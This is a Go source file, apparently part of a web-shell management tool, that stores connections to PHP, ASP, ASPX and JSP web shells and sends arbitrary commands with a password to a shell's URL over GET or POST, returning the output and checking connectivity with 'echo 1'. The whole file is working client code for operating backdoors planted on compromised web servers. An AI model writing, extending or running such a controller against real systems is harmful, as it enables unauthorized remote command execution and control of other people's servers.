package webshell

import (
	"bytes"
	"fmt"
	"io/ioutil"
	"net/http"
	"net/url"
)

type ShellType string

const (
	PHP   ShellType = "PHP"
	ASP   ShellType = "ASP"
	ASPX  ShellType = "ASPX"
	JSP   ShellType = "JSP"
	Custom ShellType = "Custom"
)

type WebShellConnection struct {
	ID        string    `json:"id"`
	Name      string    `json:"name"`
	URL       string    `json:"url"`
	Password  string    `json:"password"`
	ShellType ShellType `json:"shell_type"`
	Method    string    `json:"method"` // GET/POST
	Param     string    `json:"param"`  // default 'cmd'
	Remark    string    `json:"remark"`
}

type Executor struct{}

func (e *Executor) ExecuteCommand(conn *WebShellConnection, command string) (string, error) {
	data := url.Values{}
	data.Set(conn.Param, command)
	data.Set("pass", conn.Password) // Simple pass/key

	var resp *http.Response
	var err error

	if conn.Method == "POST" {
		resp, err = http.PostForm(conn.URL, data)
	} else {
		u, _ := url.Parse(conn.URL)
		q := u.Query()
		q.Set(conn.Param, command)
		q.Set("pass", conn.Password)
		u.RawQuery = q.Encode()
		resp, err = http.Get(u.String())
	}

	if err != nil {
		return "", fmt.Errorf("request failed: %v", err)
	}
	defer resp.Body.Close()

	body, err := ioutil.ReadAll(resp.Body)
	if err != nil {
		return "", fmt.Errorf("failed to read response: %v", err)
	}

	return string(body), nil
}

func (e *Executor) TestConnectivity(conn *WebShellConnection) (bool, error) {
	output, err := e.ExecuteCommand(conn, "echo 1")
	if err != nil {
		return false, err
	}
	return bytes.Contains([]byte(output), []byte("1")), nil
}
